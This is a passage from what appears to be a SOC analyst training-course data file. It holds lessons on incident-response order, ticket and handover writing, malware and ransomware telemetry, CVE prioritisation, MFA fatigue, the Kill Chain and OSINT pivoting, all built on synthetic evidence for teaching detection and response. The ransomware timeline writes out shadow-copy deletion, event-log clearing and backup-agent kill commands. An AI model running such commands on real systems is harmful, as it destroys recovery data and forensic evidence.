2. ISOLATE: EDR network containment (keeps host up, cuts network)
   - do NOT power off: memory dies with power
   - do NOT let the user "clean it": user actions destroy evidence
3. PRESERVE DISK: ensure EDR/forensic capture scoped; if none,
   coordinate imaging with L2/DFIR before any rebuild
4. DISABLE CREDENTIALS used on the host (they are burned)
5. DOCUMENT: every action with time + actor + result, IN the
   ticket — the sequence above becomes the evidence chain

ANTI-PATTERN: "we reimaged it, it's fine now" — the fastest way
to destroy scope evidence and guarantee the attacker's OTHER
footholds stay live.`,
        fields: [
          { name: 'CAPTURE VOLATILE FIRST', meaning: 'memory and live state disappear with power and time — the reason sequencing exists' },
          { name: 'isolate vs power off', meaning: 'containment cuts the network but keeps evidence; shutdown destroys the best evidence' },
          { name: 'credentials are burned', meaning: 'whatever ran on that host must assume compromised — accounts, tokens, keys' },
          { name: 'ANTI-PATTERN callout', meaning: 'the reimage-first reflex — well-intentioned evidence destruction' },
        ],
        proves: 'Why order of operations is the difference between containable-and-investigable vs contained-and-blind',
        doesNotProve: 'That this exact sequence fits every incident — runbooks are baselines; majors modify under incident-command authority',
        correlateWith: ['your EDR\'s containment capability', 'DFIR team\'s imaging process', 'the incident ticket'],
      },
    ],
    interview: [
      'Name the NIST 800-61 phases and the one you live in as L1.',
      'Why isolate rather than power off a compromised host? What does power destroy?',
      'What does "credentials used on that host are burned" mean operationally?',
    ],
    refs: [
      { label: 'NIST SP 800-61 — Computer Security Incident Handling Guide (Rev. 2, 2012; check CSRC for newer revisions)', note: 'the lifecycle from the source — read sections 2 and 3 at minimum' },
      { label: 'NIST SP 800-86 — Guide to Integrating Forensic Techniques into Incident Response', note: 'why evidence sequencing matters, in depth' },
    ],
    summary: {
      keyPoints: [
        'The lifecycle: preparation → detection/analysis → containment → eradication → recovery → post-incident; you live in detection/analysis and support containment.',
        'Order of operations: volatile evidence → isolation → disk preservation → credential disabling → documentation.',
        'Power-off destroys memory evidence; user self-cleaning destroys everything else.',
        'Incident declaration states severity + scope + business impact with evidence — the hinge of the lifecycle.',
      ],
      next: 'Next: tickets, handoffs and shift communication — the writing skills that make every phase above actually work.',
    },
  },

  'l1-14': {
    intro: 'Documentation is the product: cases are won and lost on tickets, handovers fail on missing context, and your career advances on written clarity more than on any single technical catch. The on-shift problem: write tickets that a reader at 03:00 — tired, without your context — can act on correctly, and hand over queues that survive the transition without loss. This lesson is deliberately practical: formats, worked examples, and the failure modes of bad writing.',
    prereqs: ['l1-09', 'l1-13'],
    baseline: [
      { context: 'Ticket quality', normal: 'Conclusion first, evidence numbered, actions timestamped, next steps named', suspicious: 'Narratives that bury the verdict in paragraph six; screenshots with no context; "see chat" references', note: 'The test: a stranger at 03:00 can act correctly without calling you — apply it before you hit submit' },
      { context: 'Handover completeness', normal: 'Open items with state + owner + next action; environment changes flagged; watch-items named', suspicious: 'Verbally-solved items with no ticket; "should be fine" assumptions; unnamed watch-items', note: 'Anything not written did not happen — the handover is a contract between shifts' },
      { context: 'Stakeholder updates', normal: 'Facts, impact, actions taken, next update time — at agreed intervals', suspicious: 'Technical logs pasted to business stakeholders; or radio silence between "looking into it" and "done"', note: 'Different audiences need different abstraction layers — learn the three update templates' },
    ],
    evidence: [
      {
        label: 'The same finding, bad and good', source: 'Ticketing system (synthetic training data)',
        kind: 'other',
        content: `--- BAD (unreadable, unverifiable, unactionable) ---
"Got weird powershell alert on some finance laptop, think it's
the phishing thing, running scans, probably nothing, will check
tomorrow. Screenshots in the chat."

--- GOOD (the professional shape) ---
TITLE: TRUE POSITIVE - malicious macro -> C2 suspected |
       corp-wks-0142 (m.chen) | escalated to L2 (INC-2251)

VERDICT: True positive - malware execution via Excel macro,
  outbound C2 to 203.0.113.99 suspected. Escalated.

EVIDENCE (UTC):
 09:02  phishing mail delivered (gateway MSG-88214, 4 recipients)
 09:14  excel.exe -> powershell.exe -enc (Sysmon 1, GUID a1b2...)
 09:14  Temp\\update.exe written + executed (Sysmon 1/11)
 09:15  connection 203.0.113.99:443 by update.exe (Sysmon 3)

ACTIONS:
 09:31  host isolated via EDR (by me, confirmed)
 09:33  m.chen credentials reset + sessions revoked
 09:35  L2 escalation INC-2251 opened with this ticket linked

NEXT ACTIONS: L2 to acquire memory image pre-existing isolation
  window; scope check on the other 3 mail recipients (none
  clicked - proxy verified).

NOT ESTABLISHED: lateral movement; credential theft beyond
  m.chen. Scope bounded by E1-E4.`,
        fields: [
          { name: 'TITLE line', meaning: 'verdict + asset + status — searchable and scannable at a glance' },
          { name: 'EVIDENCE (UTC)', meaning: 'the timeline as numbered, sourced facts — the difference between story and record' },
          { name: 'ACTIONS with times/actors', meaning: 'what changed, when, by whom — the audit trail' },
          { name: 'NEXT ACTIONS + NOT ESTABLISHED', meaning: 'the handoff: what continues, and where the honest boundary sits' },
        ],
        proves: 'The standard that makes work reviewable, transferable and auditable',
        doesNotProve: 'That good format rescues wrong analysis — format carries content; it does not replace it',
        correlateWith: ['the linked escalation ticket', 'the gateway message ID', 'the EDR action log'],
      },
      {
        label: 'A handover that survives contact with the next shift', source: 'Ticketing system (synthetic training data)',
        kind: 'other',
        content: `HANDOVER 14:00 -> 22:00, 2026-03-14

1. ACTIVE (needs action this shift):
   INC-2251 (TP phishing->C2): L2 owns; SOC watch-item =
   alerts from the other 3 recipients. Escalation criteria:
   ANY execution alert on them -> page L2 immediately.

2. WATCH (no action unless trigger):
   TKT-8420 (anomalous DNS volume, kiosk-lobby-01): held for
   network team's sensor check; trigger = volume doubles.

3. ENVIRONMENT CHANGES affecting you:
   - "OAuth consent grant" detection tuned 13:50: expect ~60%
     fewer FPs; first hours of new baseline = compare carefully.
   - Mail-gw forwarder restart window TONIGHT 02:00-02:20:
     gap expected, do not chase it.

4. OPEN QUESTIONS I could not answer (with what I tried):
   - who owns 10.10.44.9: CMDB says Facilities, Facilities
     says decommissioned; left voicemail. Check with network
     team if it fires again.`,
        fields: [
          { name: 'ACTIVE with escalation criteria', meaning: 'the next shift knows not just what is open but WHEN to act' },
          { name: 'WATCH with triggers', meaning: 'quantified thresholds instead of "keep an eye on it"' },
          { name: 'ENVIRONMENT CHANGES', meaning: 'the context that prevents mis-triage of expected anomalies' },
          { name: 'OPEN QUESTIONS with attempts', meaning: 'honest unfinished work, with the paths already tried — no duplicated effort' },
        ],
        proves: 'Continuity: the queue\'s state transfers completely in writing',
        doesNotProve: 'That the next shift will read it — culture does that; but the writing removes every excuse',
        correlateWith: ['the referenced tickets', 'the detection-change log'],
      },
    ],
    interview: [
      'What is the stranger-at-03:00 test, and how do your tickets score against it?',
      'Structure a handover for me: the four sections and what each prevents.',
      'A stakeholder asks for an update mid-incident. Give me the template you would send.',
    ],
    refs: [
      { label: 'NIST SP 800-61 — documentation and communication guidance throughout the lifecycle', note: 'the requirements your formats implement' },
    ],
    summary: {
      keyPoints: [
        'Tickets: verdict-first title, numbered UTC evidence, timestamped actions, named next steps, stated limits.',
        'Handovers: active (with triggers), watch (with thresholds), environment changes, open questions with attempts.',
        'Different audiences get different abstraction layers — business stakeholders never receive raw logs.',
        'If it is not written, it did not happen: documentation is the product, not the overhead.',
      ],
      next: 'Next, the malware and ransomware families you must recognize on sight — what they are, how they present, and what L1 does about each.',
    },
  },

  'l1-22': {
    intro: 'Malware and ransomware alerts are weekly events, and L1s need family-level recognition: what the droppers, loaders, stealers, RATs and ransomware families look like in telemetry, and what the first-response differences are. The on-shift problem: read an EDR detection (or its absence) and choose the right immediate playbook — containment and escalation severity differ enormously between an adware PUP and an active ransomware deployment. This lesson builds the recognition layer; deep analysis belongs to L2/L3.',
    prereqs: ['l1-05', 'l1-11'],
    baseline: [
      { context: 'Dropper/loader behavior', normal: 'Software installs write to Program Files with signed binaries and visible UI', suspicious: 'Office-parent script interpreters, Temp/AppData execution, encoded commands, registry persistence writes within minutes of each other', note: 'The sequence is the signature: download → execute → persist → connect, usually inside ten minutes' },
      { context: 'EDR detection names', normal: 'Specific family detections (e.g., a named stealer) with file path and process lineage', suspicious: 'Generic detections on critical processes, or tamper-protection alerts (EDR itself under attack), or detections suddenly DISABLING', note: 'A detection label is a lead, never a conclusion — verify behavior; and an EDR going quiet is itself an emergency signal' },
      { context: 'Ransomware precursors', normal: 'Backup jobs running on schedule, large file operations by backup agents', suspicious: 'Shadow-copy deletion commands, mass file-rename patterns, ransom-note filenames, backup agent stops — the final minutes before encryption', note: 'These precursors ARE the last chance: page immediately on vssadmin delete shadows / wbadmin delete catalog style commands, before encryption completes' },
    ],
    evidence: [
      {
        label: 'The ransomware precursor sequence', source: 'EDR + Sysmon (synthetic training data)',
        kind: 'edr',
        content: `# The minutes that matter (synthetic timeline, one host):

22:41:03  powershell.exe (parent: svchost.exe -k netsvcs)
          CommandLine: vssadmin delete shadows /all /quiet
          -> Windows shadow copies DELETED (Sysmon 1)
22:41:09  wevtutil cl Security   (Sysmon 1)
22:41:10  wevtutil cl System     (Sysmon 1)     <- log clearing
22:41:14  taskkill /IM backup-agent.exe /F      <- backup agent killed
22:41:30  C:\\Users\\Public\\locker.exe executed (Sysmon 1)
22:41:31+ mass file operations begin: thousands of
          *.crypt extensions + README_RESTORE.txt writes
          across user profiles and mounted shares (Sysmon 11)

# EDR: isolated the host at 22:41:52 (21 seconds into mass
# encryption). Some files encrypted; shares were NOT reached
# (isolation beat the network spread).`,
        fields: [
          { name: 'vssadmin delete shadows', meaning: 'destroying the recovery path — the single highest-urgency command string you will ever see' },
          { name: 'wevtutil cl', meaning: 'log clearing: anti-forensics that opens the question rather than closing it — event 1102 fires in the Security log when it is cleared; who cleared it, from where, and what else they touched is the investigation' },
          { name: 'taskkill backup agent', meaning: 'killing the safety net before the kill stroke — precursor, not noise' },
          { name: 'isolation at 22:41:52', meaning: 'why response speed is measured in seconds here: 21 seconds decided the share-fate of a file server' },
        ],
        proves: 'The precursor sequence and the value of seconds: containment raced encryption and limited the blast radius',
        doesNotProve: 'Entry vector or scope beyond this host — those questions start the L2 investigation (and the network-share audit)',
        correlateWith: ['file-server audit logs for share access', 'the ransom note (family identification for L2)', 'backup integrity status'],
      },
      {
        label: 'Stealer-family behavior in telemetry', source: 'Sysmon (synthetic training data)',
        kind: 'sysmon',
        content: `# Infostealer pattern (browser credential + session theft):

09:20:11  Process: C:\\Users\\j.abiodun\\Downloads\\CV_pdf.scr
          (Sysmon 1; parent: firefox.exe; unsigned; hash no-rep)
09:20:14  File reads concentrated in:
          %LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\
            Login Data, Cookies, Local State   (Sysmon 10/11)
09:20:15  Read: %APPDATA%\\discord\\Local Storage ...
09:20:16  Process access: lsass.exe (Sysmon 10,
          GrantedAccess pattern consistent with credential dump)
09:20:18  HTTPS POST, 41 KB upload to 198.51.100.20
          (Sysmon 3; raw IP, no DNS)

# The behavioral fingerprint: browser-store reads + LSASS access
# + compact outbound upload, inside eight seconds of execution.`,
        fields: [
          { name: 'CV_pdf.scr via firefox.exe', meaning: 'download-and-run: the .scr double-extension costume on a file users expect to be a document' },
          { name: 'Login Data, Cookies, Local State', meaning: 'the exact files holding saved passwords and session tokens — reading them is the theft' },
          { name: 'process access lsass.exe', meaning: 'credential-memory access — the boundary between spyware and full compromise' },
          { name: '41 KB POST to raw IP', meaning: 'the exfiltration: small enough to miss on volume alerts, which is why process context matters' },
        ],
        proves: 'Complete infostealer behavior: entry, harvest, credential access, exfil — readable in seven events',
        doesNotProve: 'What was IN the stolen data (content unknown without the binary) — which is why credential resets are mandatory regardless',
        correlateWith: ['affected account password/token resets', 'the binary (sandbox for L2)', 'the exfil destination reputation'],
      },
    ],
    interview: [
      'Walk me through the ransomware precursor sequence and why seconds matter.',
      'What does an EDR tamper-protection alert mean, and what is your immediate action?',
      'Why do password and session-token resets follow every infostealer case, even without knowing what was stolen?',
    ],
    refs: [
      { label: 'MITRE ATT&CK — Impact: Data Encrypted for Impact (T1486), Inhibit System Recovery (T1490)', note: 'the technique pages behind the precursor sequence' },
      { label: 'CISA #StopRansomware advisories', note: 'current family intelligence and response guidance, publicly maintained' },
    ],
    summary: {
      keyPoints: [
        'Family recognition drives response: PUP vs stealer vs RAT vs ransomware get different playbooks and urgencies.',
        'Ransomware precursors (shadow deletion, backup kills, log clearing) are page-immediately events.',
        'Stealer signature: browser-store reads + LSASS access + compact upload, seconds after execution.',
        'EDR detections are leads; EDR tampering or silence is itself an emergency.',
      ],
      next: 'Next: vulnerabilities, CVEs and patching — reading risk like an analyst when the alert is about what COULD happen rather than what did.',
    },
  },

  'l1-23': {
    intro: 'Vulnerability alerts are about potential, not events — a different mental muscle: the attacker has not done anything yet, and your job is to help decide which weakness gets fixed first and what detection coverage buys time meanwhile. The on-shift problem: read a CVE, its CVSS, the asset\'s exposure and the exploit intelligence, and produce a defensible prioritization — not "criticals first" by rote, but risk in context. This lesson teaches the vocabulary and the triage judgment.',
    prereqs: ['l1-17'],
    baseline: [
      { context: 'Scanner findings', normal: 'A steady backlog: old CVEs on internal systems, misconfigurations, SSL certificate expiries', suspicious: 'A NEW critical with public exploit code, on internet-facing assets, with no patch available yet — the 0-day posture problem', note: 'Prioritization = severity × exposure × exploitability × asset value; CVSS alone is the start of the conversation, not the end' },
      { context: 'Exploit intelligence', normal: 'Most CVEs never see real-world exploitation; vendor advisories note "no known exploits"', suspicious: 'CISA KEV listing, public PoC on exploit databases, mass scanning for the specific vulnerability within days of disclosure', note: 'KEV (Known Exploited Vulnerabilities) changes the priority calculus entirely — that is the catalog\'s entire purpose' },
      { context: 'Emergency patching windows', normal: 'Patches ride the monthly cycle with testing', suspicious: 'Out-of-band emergency patching discussions — which risk introducing the very instability you are watching for', note: 'After emergency patching, expect application-behavior anomalies and treat them as possibly patch-related before blaming attackers' },
    ],
    evidence: [
      {
        label: 'One CVE, three assets, three priorities', source: 'Vulnerability management system (synthetic training data)',
        kind: 'other',
        content: `CVE-2026-12345 (synthetic) - remote code execution in
ExampleSoft Gateway 4.x. CVSS 9.8 (AV:N/AC:L/PR:N/UI:N).
Public PoC exists. CISA KEV: LISTED.

ASSET            EXPOSURE        VERSION   PRIORITY + WHY
vpn-gw-01        internet-facing 4.2.1     P1 - exposed + KEV + PoC;
                                           virtual patch at WAF today,
                                           vendor patch tonight
app-int-05       internal only    4.2.1     P2 - not exposed, exploit
                                           requires network reach;
                                           patch in this week's window
lab-test-02      isolated VLAN   4.1.9     P3 - no exposure, no data;
                                           next maintenance cycle

DETECTION COVERAGE (the SOC's contribution): signature for the
known exploit pattern deployed 11:20; alert owner: SOC L1 queue.
Watch-item: ANY unexpected connection handling on tcp/8443
service paths of the two P1/P2 assets.`,
        fields: [
          { name: 'CVSS 9.8 (AV:N/AC:L/PR:N/UI:N)', meaning: 'network-reachable, low complexity, no privileges, no user interaction — the severity mechanics' },
          { name: 'CISA KEV: LISTED', meaning: 'confirmed real-world exploitation — the single heaviest prioritization signal' },
          { name: 'P1/P2/P3 reasoning', meaning: 'identical vulnerability, different exposure — priority is a property of the pair, not the CVE' },
          { name: 'DETECTION COVERAGE', meaning: 'the SOC\'s stopgap while patching catches up: virtual patching + exploit signatures' },
        ],
        proves: 'Contextual prioritization: same CVE, three defensible priorities, with the detection stopgap named',
        doesNotProve: 'That lower-priority assets are safe — P2/P3 are scheduling decisions with stated reasoning, not safety claims',
        correlateWith: ['CISA KEV catalog', 'asset exposure (firewall/CDN configs)', 'the patch status tracker'],
      },
      {
        label: 'CVSS vectors read like an analyst', source: 'Training reference (synthetic training data)',
        kind: 'other',
        content: `CVSS v3.1 base vector, annotated:
AV:N  Attack Vector: Network - remotely reachable, the scary one
AC:L  Attack Complexity: Low - reliable exploitation
PR:N  Privileges Required: None - pre-auth
UI:N  User Interaction: None - no click needed
S:U   Scope: Unchanged
C:H/I:H/A:H  Confidentiality/Integrity/Availability: all High

WHAT IT MEANS: a remote, unauthenticated, reliable, full-impact
vulnerability. Genuinely serious.

WHAT IT DOES NOT MEAN: that it is exploitable in YOUR deployment.
Mitigating configuration, authentication in front, network
position and vendor workarounds all modify real-world risk.
Also NOT included: whether anyone is actually exploiting it
(that is threat intelligence - KEV) or whether the asset matters
(that is your CMDB).

ANALYST MATH: CVSS severity x asset context x exposure x
exploitation intelligence = working priority.`,
        fields: [
          { name: 'the annotated vector', meaning: 'each component is a fact about the vulnerability mechanics — learn to read them at sight' },
          { name: 'WHAT IT DOES NOT MEAN', meaning: 'CVSS is deployment-blind and threat-blind: it scores the bug, not your risk' },
          { name: 'ANALYST MATH', meaning: 'the four-factor multiplication that produces defensible priority' },
        ],
        proves: 'How to read severity mechanically without treating it as destiny',
        doesNotProve: 'Anything about your environment until asset context joins the calculation',
        correlateWith: ['NVD entry for the CVE', 'vendor advisory (workarounds!)', 'CISA KEV catalog'],
      },
    ],
    interview: [
      'CVSS 9.8 on an internal, isolated test system: what is your priority and your reasoning?',
      'What is the CISA KEV catalog and why does a KEV listing outrank raw CVSS?',
      'What can the SOC contribute to vulnerability response while a patch is pending?',
    ],
    refs: [
      { label: 'FIRST — Common Vulnerability Scoring System (CVSS) specification (v3.1; v4.0 current)', note: 'the vector semantics from the standards body' },
      { label: 'NIST National Vulnerability Database (NVD) + CISA Known Exploited Vulnerabilities (KEV) catalog', note: 'the two public sources you will check on every critical CVE' },
    ],
    summary: {
      keyPoints: [
        'CVSS scores the vulnerability; risk = severity × exposure × exploitability × asset value in YOUR estate.',
        'CISA KEV listing is the heaviest prioritization signal — confirmed exploitation in the wild.',
        'The SOC\'s stopgaps while patching: virtual patching, exploit signatures, watch-items.',
        'Post-emergency-patch anomalies may be patch side-effects — consider that before crying attacker.',
      ],
      next: 'Next: social engineering beyond email — vishing, smishing and pretexting — and how those cases differ from phishing.',
    },
  },

  'l1-24': {
    intro: 'Not every attack arrives by email: vishing rings the helpdesk, smishing texts the phone, pretexting walks in the story. These cases need different evidence (call logs, helpdesk tickets, MFA push patterns) and different stakeholders (helpdesk, HR, physical security). The on-shift problem: recognize the social-engineering family from its telemetry signature and know the specific quick checks — especially MFA-fatigue patterns and helpdesk reset abuse — that catch them.',
    prereqs: ['l1-12'],
    baseline: [
      { context: 'MFA push notifications', normal: 'One push per logon attempt, answered promptly during working hours', suspicious: 'Bursts of pushes at 03:00 (fatigue attacks — spam until the user approves to stop the buzzing), or pushes followed by approval from an unusual location', note: 'The fatigue pattern is visible in identity logs BEFORE compromise: many MFA requests, few completions, odd hours — alert on the pattern, not the success' },
      { context: 'Helpdesk password resets', normal: 'Resets follow the verification procedure; volumes match baseline', suspicious: 'Resets for executives initiated by phone with incomplete verification, especially before unusual sign-ins', note: 'The helpdesk IS an attack surface: reset + immediate suspicious sign-in is the two-event signature' },
      { context: 'Reported odd contacts', normal: 'Occasional cold calls to staff, mostly sales', suspicious: 'Callers with internal org-chart knowledge claiming executive authority, urgent payment or credential requests', note: 'Pretext quality is the tell: real names, real projects, manufactured urgency — treat staff reports as sensor data' },
    ],
    evidence: [
      {
        label: 'MFA fatigue — the pattern before the compromise', source: 'Identity provider MFA logs (synthetic training data)',
        kind: 'entra',
        content: `# MFA push events for r.varga, 2026-03-14 (synthetic):

03:12:04  MFA request (push)  -> no response
03:12:34  MFA request (push)  -> no response
03:13:02  MFA request (push)  -> no response
03:13:35  MFA request (push)  -> no response
   ... 43 further requests at ~30s intervals ...
04:47:51  MFA request (push)  -> APPROVED
04:47:55  Sign-in success      from 203.0.113.201 (unknown ASN,
                               first-seen country)
04:48:10  Mailbox access begins (new mail rule created 04:49)

# The shape: 49 pushes, 49 ignored, ONE approval at 4:47am.
# The user was asleep; the approval stopped the buzzing.`,
        fields: [
          { name: 'pushes at ~30s intervals', meaning: 'automated fatigue tooling: the attacker is hammering, not guessing' },
          { name: 'the 04:47 APPROVAL', meaning: 'the fatigue success — a human approving to stop the noise, not authenticating' },
          { name: 'unknown ASN + first-seen country', meaning: 'the context that turns the approval into an incident rather than an odd night' },
          { name: 'new mail rule at 04:49', meaning: 'the follow-on: BEC-style persistence (mail forwarding) within minutes' },
        ],
        proves: 'The complete fatigue attack: pattern, capitulation, and immediate post-compromise behavior',
        doesNotProve: 'The initial credential compromise method — how the attacker got the password is a separate question the case must still answer',
        correlateWith: ['the sign-in detail (device, IP history)', 'mail rule audit (what forwarding was set)', 'user interview for the approval'],
      },
      {
        label: 'Helpdesk reset + suspicious sign-in — the two-event signature', source: 'Helpdesk ticketing + identity logs (synthetic training data)',
        kind: 'other',
        content: `HELPDESK TICKET HD-99121 (synthetic):
 14:02  Caller: "Dana Whitfield (CFO)" - phone number matches
        nothing on file; caller ID spoofed (number presented
        belongs to a disconnected line per carrier lookup).
        Request: password reset, "board call in 10 minutes".
 14:03  Verification: FAILED 2 of 3 questions; agent escalated
        per procedure; caller hung up.

IDENTITY LOGS same window:
 14:05  3x failed password attempts for d.whitfield
        (source: 198.51.100.31)
 14:06  2x MFA push requests for d.whitfield -> denied by user

READING: a failed vishing attempt that PIVOTED to direct
credential attacks within minutes. Same actor, same goal.
The helpdesk's failed verification is the attack being stopped;
the follow-on failures are the attack continuing by other means.`,
        fields: [
          { name: 'caller ID mismatch + failed verification', meaning: 'the social engineering attempt, documented by the control that stopped it' },
          { name: '14:05-14:06 identity failures', meaning: 'the pivot: attacker switches channels within minutes — correlation across helpdesk + identity is the whole case' },
          { name: 'READING paragraph', meaning: 'the synthesis: one actor, multiple channels, one goal — the story the separate logs tell together' },
        ],
        proves: 'Why helpdesk and identity telemetry belong in the same investigation — the attack crosses both',
        doesNotProve: 'Actor identity — spoofed caller IDs and burners are unattributable at L1; the case output is the pattern, not a name',
        correlateWith: ['identity protection risk detections for d.whitfield', 'any OTHER executives receiving similar calls (pattern check)', 'carrier/fraud team contact'],
      },
    ],
    interview: [
      'Describe the MFA fatigue pattern and why it is visible BEFORE compromise.',
      'A helpdesk reset request fails verification; three minutes later the same account shows failed password attempts. What is happening and what do you do?',
      'Why is the helpdesk an attack surface, and what controls cover it?',
    ],
    refs: [
      { label: 'NIST SP 800-63B — Digital Identity Guidelines (Authentication) — on push notification risks and phishing-resistant factors', note: 'the authoritative framing of why MFA fatigue exists and what mitigates it' },
      { label: 'FTC / CISA consumer guidance on impersonation and vishing (public resources)', note: 'current social-engineering patterns described publicly' },
    ],
    summary: {
      keyPoints: [
        'Social engineering spans channels: vishing (voice), smishing (SMS), pretexting (story) — evidence spans helpdesk, telephony and identity systems.',
        'MFA fatigue: many pushes at odd hours, one approval — alert on the pattern before the success.',
        'Helpdesk + identity correlation catches reset-abuse: failed verification followed by direct credential attacks.',
        'Spoofed caller IDs are unattributable — the deliverable is the pattern and the hardened procedure, not a suspect.',
      ],
      next: 'Next, the Cyber Kill Chain — the seven-stage model that organizes everything you have learned into campaign-level evidence.',
    },
  },

  'l1-15': {
    intro: 'The Cyber Kill Chain gives your scattered detections a narrative spine: recon, weaponization, delivery, exploitation, installation, C2, actions — seven stages where every alert you have triaged has a place. The on-shift problem: when you see delivery (a phishing mail) and C2 (a beacon), the model tells you what stages MUST have happened in between (exploitation, installation) even without alerts — and therefore what to hunt for. Used honestly, it is an investigation checklist; used lazily, it becomes linear fiction. This lesson teaches both the power and the limits.',
    prereqs: ['l1-11', 'l1-22'],
    baseline: [
      { context: 'Kill chain stage coverage', normal: 'Detections spread across stages: delivery (email), exploitation (EDR), C2 (network)', suspicious: 'All detections clustered at one stage — usually delivery — with nothing watching installation or C2', note: 'Stage gaps are coverage findings: map your queue\'s detections to stages and the empty stages are your blind spots' },
      { context: 'Stage evidence strength', normal: 'Each stage claim backed by its specific evidence type (mail logs, process events, network flows)', suspicious: 'Stage labels applied by rule names rather than actual evidence ("must be exploitation because the alert said so")', note: 'A detection label is a hypothesis about a stage, not the stage itself — verify the underlying behavior' },
      { context: 'Multi-stage intrusions', normal: 'Campaigns that walk the chain in order over days', suspicious: 'Stages appearing out of order or missing entirely — attackers skip, parallelize and blend stages', note: 'The model is a checklist for completeness, not a law of motion — modern intrusions are messier than the poster' },
    ],
    evidence: [
      {
        label: 'One incident, mapped to the chain', source: 'Case reconstruction (synthetic training data)',
        kind: 'other',
        content: `INCIDENT REVIEW: the m.chen phishing case (INC-2251), mapped:

1. RECONNAISSANCE     not observed. (Attacker registered
                     lookalike domain 6 days prior - external
                     intel, weak signal, would not have alerted.)
2. WEAPONIZATION     not observable. (Attacker-side: macro
                     document crafted. No telemetry by design.)
3. DELIVERY          OBSERVED: 09:02 gateway delivery, 4
                     recipients (mail gateway).
4. EXPLOITATION      OBSERVED: 09:14 excel.exe -> powershell.exe
                     (Sysmon 1): the macro executed code.
5. INSTALLATION      OBSERVED: 09:14 Temp\\update.exe written
                     and executed (Sysmon 1/11); scheduled-task
                     creation blocked by policy (event 4698
                     + EDR block) - persistence ATTEMPTED.
6. COMMAND & CONTROL OBSERVED: 09:15+ regular 12-min beaconing
                     to 203.0.113.99:443 (Sysmon 3/flows).
7. ACTIONS ON OBJECTIVES   NOT OBSERVED in the response window
                     (isolation at 09:31; no exfil volume, no
                     lateral movement).

INVESTIGATION IMPLICATION: stages 1-2 are attacker-side and
mostly invisible; the SOC chain starts at 3. Stage 7 did NOT
happen - and that is the success story the metrics count.`,
        fields: [
          { name: 'not observed / not observable', meaning: 'the honest taxonomy: some stages leave no telemetry BY DESIGN (attacker-side), others are coverage gaps (yours to fix)' },
          { name: 'stages 3-6 OBSERVED with sources', meaning: 'each claim pinned to its evidence family — the chain as an evidence index' },
          { name: 'INVESTIGATION IMPLICATION', meaning: 'the professional read: where visibility begins, and what "no stage 7" actually means' },
        ],
        proves: 'The chain as a completeness checklist: what happened, what was blocked, what never occurred',
        doesNotProve: 'Linearity — real intrusions jump around; the mapping is imposed for analysis, not claimed as the attacker\'s plan',
        correlateWith: ['the original case tickets', 'detection coverage map by stage'],
      },
      {
        label: 'Coverage map — the chain as a SOC audit', source: 'Detection inventory analysis (synthetic training data)',
        kind: 'other',
        content: `STAGE                 DETECTIONS PRESENT            COVERAGE
Reconnaissance        external intel feeds only        WEAK (inherent)
Weaponization         none possible                    N/A (attacker-side)
Delivery              mail gateway, SPF/DMARC, URL     STRONG
                      detonation, attachment sandboxing
Exploitation          EDR exploit-block, Sysmon 1      STRONG
                      office-spawns-script rules
Installation          persistence rules (Run keys,     ADEQUATE
                      services, tasks, WMI), 4698/7045
Command & Control     beaconing analytics, JA3-ish     MODERATE
                      fingerprints, destination rep
Actions on Objectives exfil volume, rare-destination   MODERATE-WEAK
                      upload, egress DLP

FINDING: egress detection is the weakest link - and it is the
stage where damage becomes loss. Filed as coverage finding
CF-118 with the detection-engineering backlog.`,
        fields: [
          { name: 'WEAK (inherent)', meaning: 'some stages cannot be seen from inside — an honest limit, not a failure' },
          { name: 'MODERATE-WEAK egress row', meaning: 'the audit output that matters: where to invest next' },
          { name: 'CF-118', meaning: 'coverage findings are tracked like vulnerabilities — with owners and priorities' },
        ],
        proves: 'The chain doubles as a coverage audit framework — empty stages are a roadmap',
        doesNotProve: 'That stage coverage equals detection quality — a rule existing on paper is not a rule firing correctly (that is L3 validation work)',
        correlateWith: ['the detection inventory', 'purple-team validation results (L3 territory, discussed later in the course)'],
      },
    ],
    interview: [
      'Name the seven stages and give the evidence family that covers each in a typical SOC.',
      'Why are stages 1-2 usually invisible, and what does that mean about where SOC visibility begins?',
      'An intrusion shows delivery and C2 alerts but no exploitation alert. What does the model tell you to hunt for, and why?',
    ],
    refs: [
      { label: 'Hutchins, Cloppert, Amin — Intelligence-Driven Computer Network Defense Informed by Analysis of Adversary Campaigns and Intrusion Kill Chains (Lockheed Martin, 2011)', note: 'the original paper — read the intent, not just the diagram' },
      { label: 'MITRE ATT&CK — the modern successor framing (tactics vs the kill chain\'s stages)', note: 'how the industry evolved the idea, and why both models still coexist' },
    ],
    summary: {
      keyPoints: [
        'Seven stages; every alert has a place; gaps between observed stages are hunt directives.',
        'Attacker-side stages (recon, weaponization) are largely invisible — SOC visibility starts at delivery.',
        'The chain is an analysis overlay, not a law: modern intrusions skip and parallelize stages.',
        'Mapping detections to stages audits your coverage — the empty stages are the roadmap.',
      ],
      next: 'Next: OSINT enrichment — taking indicators and questions to public sources, safely and legally, and pivoting without burning yourself or the case.',
    },
  },

  'l1-25': {
    intro: 'OSINT turns a bare indicator into context: who registered that domain, what infrastructure clusters around it, what has been published about that malware family. But it is also the easiest place for an analyst to ruin a case — by tipping off attackers (querying their infrastructure carelessly), by contaminating the investigation (logging into phishing pages), or by stepping over legal lines. The on-shift problem: enrich through public sources methodically, know the safety rules, and know when to stop and escalate instead.',
    prereqs: ['l1-10'],
    baseline: [
      { context: 'Passive enrichment (safe default)', normal: 'Passive DNS, WHOIS/RDAP history, reputation archives, published reports — no packets touch the target', suspicious: 'Nothing here is suspicious per se — the RISK is the analyst switching to active scanning out of curiosity', note: 'Passive-first is the rule; active techniques (port scans, direct fetches) need authorization and separation from production egress' },
      { context: 'Pivoting chains', normal: 'Indicator → domain → registration data → related domains → infrastructure cluster, all documented', suspicious: 'Pivot spirals: analyst follows seventeenth-level connections, case stalls, notebook fills with unvalidated links', note: 'Pivot discipline: every hop must serve the current case question, and gets logged with its source and confidence' },
      { context: 'Contact with attacker infrastructure', normal: 'NONE — analysis happens against records, not live systems', suspicious: 'Fetching URLs from analyst workstations, "test" logins on phishing pages, scanning C2 hosts from the corporate range', note: 'These actions alert operators, burn indicators, and can constitute unauthorized access — the fastest way to turn an incident into two incidents' },
    ],
    evidence: [
      {
        label: 'A documented pivot chain', source: 'OSINT worklog (synthetic training data)',
        kind: 'other',
        content: `CASE: INC-2251 enrichment for 203.0.113.99 (C2)

PIVOT LOG (passive sources only):
HOP 1  Passive DNS (recorded history):
       203.0.113.99 <- cdn-stats-example.net (first seen 6d ago)
       same IP hosted 14 other domains in past 90d
